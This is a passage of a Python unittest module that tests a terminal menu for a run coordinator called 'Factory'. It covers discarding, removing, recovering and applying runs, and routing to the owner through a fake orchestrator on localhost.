    def test_removing_and_discarding_work_on_the_first_try(self):
        run_id = self.stopped_run()
        self.menu("1", "x", self.exits_at(challenge), "", "")
        self.assertEqual(self.states(), {run_id: "discarded"})
        self.menu("1", "r", self.exits_at(challenge), "")
        self.assertIn("Removed from the list.", self.text)
        self.assertEqual(self.states(), {})
        self.assertNotIn("not available", self.text)

    def assert_nothing_sent(self):
        self.assertIn(
            "Factory restarted while you were deciding, so nothing was sent.",
            self.text,
        )

    def ready_shown_as_failed(self):
        """A run shown as failed whose coordinator could only ever save "ready"."""
        run_id = self.start()
        self.in_state(run_id, "ready")
        with self.orchestrator.lock:
            self.orchestrator.broken = True  # as after a state file it cannot write
            run = self.orchestrator.runs[run_id]
            run.state, run.reason = "failed", "checks"
        return run_id

    def test_a_discard_waits_when_the_new_coordinator_has_another_state(self):
        run_id = self.ready_shown_as_failed()
        self.menu("1", "x", self.exits_at(challenge), "", "")
        self.assert_nothing_sent()
        self.assertEqual(self.states(), {run_id: "ready"})

    def test_a_clear_sends_nothing_when_one_run_has_another_state(self):
        other = self.stopped_run()
        self.engines.hold.clear()
        kept = self.ready_shown_as_failed()
        self.menu("c", self.exits_at(challenge), "")
        self.assert_nothing_sent()
        self.assertEqual(self.states(), {kept: "ready", other: "stopped"})

    def test_a_removal_waits_when_the_result_on_screen_is_gone(self):
        self.result_options = {"check": "failed"}
        run_id = self.start()
        self.in_state(run_id, "failed")
        self.menu("1", "r", self.exits_at(challenge), "")
        self.assert_nothing_sent()
        self.assertEqual(self.states(), {run_id: "failed"})
        self.menu("1", "r", challenge, "")  # as the new coordinator shows it
        self.assertEqual(self.states(), {})

    def test_a_new_goal_typed_while_it_exits_still_starts(self):
        self.menu(
            "n", self.exits_at("Add a thing"), "1", "", "", "", "", "", challenge,
            "", "",
        )  # fmt: skip
        self.assertNotIn("not available", self.text)
        self.assertEqual(len(self.states()), 1)

    def test_reading_on_after_it_exits_stays_in_the_menu(self):
        self.stopped_run()
        self.menu("1", "p", self.exits_at(""), "", "")
        self.assertNotIn("not available", self.text)
        self.assertEqual(self.starts, 1)

    def test_another_change_is_not_sent_and_says_so(self):
        run_id = self.building()
        self.menu("1", "s", self.exits_at("yes"), "", "")
        self.assertIn(
            "Factory restarted while you were deciding, so nothing was sent.",
            self.text,
        )
        # The restart ended the run; no stop reached the new coordinator.
        self.assertEqual(self.states(), {run_id: "failed"})

    def test_the_screen_refreshing_itself_starts_nothing(self):
        self.menu(Idle(lambda: self.shut_down()), "")
        self.assertEqual(self.starts, 0)


class OwnerRoutingTests(unittest.TestCase):
    """``open_menu`` and the owner's close, over the fake's real socket."""

    @contextmanager
    def fake(self, scenario):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            with FakeOrchestrator(root, WORKSPACE, scenario) as fake:
                self.box = SimpleNamespace(
                    state_root=lambda: root, BoxError=RuntimeError
                )
                yield fake

    def test_slash_factory_opens_the_orchestrator_then_workflows(self):
        connection = {"url": "http://127.0.0.1:1234", "password": "synthetic-only"}
        owner = SimpleNamespace(ready=True, closing=False, connection=connection)
        written, replies = [], ["w", ""]

        class Terminal:
            def write(self, text, *, deadline):
                written.append(text)

            def line(self, *, deadline, cancelled, prompt=None, echo=False, **_):
                written.append(prompt)
                return (replies.pop(0) + "\n").encode()

        @contextmanager
        def attach(*args, **kwargs):
            yield SimpleNamespace(peer_pid=legacy.os.getpid(), connection=connection)

        with (
            self.fake("mockup") as fake,
            patch.object(legacy.workspace_service, "_attach_control", attach),
            patch.object(legacy.factory_mcp, "_native_source", return_value=None),
            patch.object(legacy.factory_mcp, "_native_root", return_value=True),
        ):
            legacy.open_menu(
                self.box,
                Path("workspace.json"),
                {"id": WORKSPACE},
                owner,
                "ses_native_root",
                Terminal(),
                deadline=legacy.monotonic() + 30,
                cancelled=lambda: False,
            )
            text = "".join(written)
            self.assertLess(
                text.index("goals and agents"), text.index("Factory · live workspace")
            )
            self.assertEqual(replies, [])
            self.assertEqual(fake.calls, [])

    def test_the_screens_signal_opens_their_run(self):
        connection = {"url": "http://127.0.0.1:1234", "password": "synthetic-only"}
        owner = SimpleNamespace(ready=True, closing=False, connection=connection)
        written, replies = [], ["", ""]  # back to the list, then out

        class Terminal:
            def write(self, text, *, deadline):
                written.append(text)

            def line(self, *, deadline, cancelled, prompt=None, echo=False, **_):
                written.append(prompt)
                return (replies.pop(0) + "\n").encode()

        @contextmanager
        def attach(*args, **kwargs):
            yield SimpleNamespace(peer_pid=legacy.os.getpid(), connection=connection)

        with (
            self.fake("mockup") as fake,
            patch.object(legacy.workspace_service, "_attach_control", attach),
            patch.object(legacy.factory_mcp, "_native_source", return_value=None),
            patch.object(legacy.factory_mcp, "_native_root", return_value=True) as root,
        ):
            legacy.open_menu(
                self.box,
                Path("workspace.json"),
                {"id": WORKSPACE},
                owner,
                f"ses_native_root:{fake.run_ids[0]}",
                Terminal(),
                deadline=legacy.monotonic() + 30,
                cancelled=lambda: False,
            )
            text = "".join(written)
            # The run's screen comes first, the list only once it is left.
            self.assertLess(text.index("\nRun: "), text.index("goals and agents"))
            self.assertEqual(root.call_args.args[-1], "ses_native_root")
            self.assertEqual(replies, [])
            self.assertEqual(fake.calls, [])

    def test_an_earlier_windows_coordinator_is_reached_and_not_the_workflows(self):
        connection = {"url": "http://127.0.0.1:1234", "password": "synthetic-only"}
        owner = SimpleNamespace(ready=True, closing=False, connection=connection)
        written, replies = [], ["1", "", "w", ""]

        class Terminal:
            def write(self, text, *, deadline):
                written.append(text)

            def line(self, *, deadline, cancelled, prompt=None, echo=False, **_):
                written.append(prompt)
                return (replies.pop(0) + "\n").encode()

        @contextmanager
        def attach(*args, **kwargs):
            yield SimpleNamespace(peer_pid=legacy.os.getpid(), connection=connection)

        with (
            self.fake("mockup") as fake,
            patch.object(legacy.workspace_service, "_attach_control", attach),
            patch.object(legacy.factory_mcp, "_native_source", return_value=None),
            patch.object(legacy.factory_mcp, "_native_root", return_value=True),
            # Its legacy actions refuse every window but the one that started it.
            patch.object(legacy.factory_client, "snapshot", return_value=None),
            patch.object(factory_orch_daemon, "ensure") as ensure,
        ):
            menu = legacy.OwnerMenu(self.box, None, {"id": WORKSPACE}, owner)
            menu.start()
            menu.open(
                "ses_native_root",
                Terminal(),
                deadline=legacy.monotonic() + 30,
                cancelled=lambda: False,
            )
            menu.close()
            ensure.assert_not_called()
            text = "".join(written)
            self.assertIn("Add a workspace summary command", text)
            self.assertIn("belong to the window that started Factory", text)
            self.assertEqual(replies, [])
            self.assertEqual(fake.calls, [])

    def test_slash_factory_lists_saved_runs_and_starts_only_on_request(self):
        connection = {"url": "http://127.0.0.1:1234", "password": "synthetic-only"}
        owner = SimpleNamespace(ready=True, closing=False, connection=connection)

        @contextmanager
        def attach(*args, **kwargs):
            yield SimpleNamespace(peer_pid=legacy.os.getpid(), connection=connection)

        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            save_runs(root)
            box = SimpleNamespace(state_root=lambda: root, BoxError=RuntimeError)
            fake = FakeOrchestrator(root, WORKSPACE, "mockup")
            self.addCleanup(fake.close)
            written, replies = [], []

            class Terminal:
                def write(self, text, *, deadline):
                    written.append(text)

                def line(self, *, deadline, cancelled, prompt=None, echo=False, **_):
                    written.append(prompt)
                    return (replies.pop(0) + "\n").encode()

            def open_menu(*typed):
                written.clear()
                replies[:] = typed
                legacy.OwnerMenu(
                    box, root / "workspace.json", {"id": WORKSPACE}, owner
                ).open(
                    "ses_native_root",
                    Terminal(),
                    deadline=legacy.monotonic() + 30,
                    cancelled=lambda: False,
                )
                self.assertEqual(replies, [])
                return "".join(written)

            with (
                patch.object(legacy.workspace_service, "_attach_control", attach),
                patch.object(legacy.factory_mcp, "_native_source", return_value=None),
                patch.object(legacy.factory_mcp, "_native_root", return_value=True),
                patch.object(factory_orch_daemon, "ensure") as ensure,
            ):
                ensure.side_effect = lambda *args: fake.start()
                text = open_menu("")
                self.assertIn("Factory is not running yet", text)
                self.assertIn(f"1. {READY} · ready · Changes saved", text)
                self.assertIn(f"2. {FAILED} · failed", text)
                self.assertIn("[n] New goal", text)
                text = open_menu("zz", "")
                self.assertIn("That is not a menu choice. Nothing was started.", text)
                ensure.assert_not_called()
                # A new goal goes straight to its first question.
                text = open_menu("n", "", "")
                ensure.assert_called_once()
                self.assertIn("Starting Factory", text)
                self.assertIn("Goal (one line", text)
                self.assertIn("Add a workspace summary command", text)
                self.assertEqual(fake.calls, [])

    def test_close_asks_the_coordinator_it_started_to_exit(self):
        for scenario, closed in (("unavailable", True), ("mockup", False)):
            with self.subTest(scenario=scenario), self.fake(scenario) as fake:
                owner = SimpleNamespace(ready=True, closing=False)
                menu = legacy.OwnerMenu(self.box, None, {"id": WORKSPACE}, owner)
                menu.close()  # never started: nothing to release
                menu.start()
                menu._ensure()  # one already serves: it keeps its own lifecycle
                menu.close()
                self.assertEqual(fake.calls, [])
                with (
                    patch.object(factory_orch_daemon, "running", return_value=False),
                    patch.object(factory_orch_daemon, "ensure"),
                ):
                    menu = legacy.OwnerMenu(self.box, None, {"id": WORKSPACE}, owner)
                    menu.start()
                    menu._ensure()
                menu.close()
                self.assertEqual(fake.calls, [("orch_shutdown", {})])
                self.assertEqual(fake.closed, closed)


@unittest.skipUnless(
    "orch_recover" in protocol.WRITE_ACTIONS, "needs the recovery contract"
)
class RecoveryMenuTests(_MenuCase):
    def test_recovery_needs_yes_and_its_outcome_is_shown(self):
        with self.fake("recover") as fake:
            run_id = fake.run_ids[0]
            self.menu("1", "c", "no", "c", "yes", "", "")
            self.assertIn("recovery needed", self.text)
            self.assertIn("Apply: Recover the unfinished apply first", self.text)
            self.assertIn("puts your original files back", self.text)
            self.assertEqual(fake.calls, [("orch_recover", {"run_id": run_id})])

    def test_declining_recovery_says_so_on_the_next_screen(self):
        with self.fake("recover") as fake:
            self.menu("1", "c", "no", "", "")
            screens = "".join(self.shown).split(CLEAR)
            said = [s for s in screens if s.startswith("\nNothing was changed.\n")]
            self.assertEqual(len(said), 1)
            self.assertEqual(fake.calls, [])

    def test_a_refused_checkout_can_be_applied_again(self):
        with self.fake("ready") as fake:
            run = fake._runs[-1]
            run.view["result"]["apply"].update(blockers=["checkout"], needs=[])
            fake._touch(run)
            self.menu("1", "a", challenge, "", "", size=(80, 200))
            self.assertIn("The last apply was refused.", self.text)
            self.assertEqual([action for action, _ in fake.calls], ["orch_apply"])


if __name__ == "__main__":
    unittest.main()
